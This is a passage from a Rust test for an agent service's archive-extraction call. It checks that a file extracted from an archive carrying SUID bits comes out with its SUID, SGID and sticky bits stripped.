    let ok_resp = svc
        .extract_archive(ExtractHostArchiveRequest {
            archive_path: suid_gz.to_string_lossy().into_owned(),
            destination_dir: dest_dir.to_string_lossy().into_owned(),
            overwrite: true,
        })
        .await;
    assert!(
        matches!(ok_resp, AgentResponse::HostArchiveExtracted(ref r) if r.entries_extracted == 1),
        "expected safe extraction with SUID stripped, got {ok_resp:?}"
    );
    let extracted_file = dest_dir.join("bin").join("helper.sh");
    assert!(extracted_file.exists());
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt as _;
        let mode = fs::metadata(&extracted_file).unwrap().permissions().mode();
        assert_eq!(
            mode & 0o7000,
            0,
            "SUID/SGID/sticky bits MUST be stripped, got mode {mode:o}"
        );
    }
}
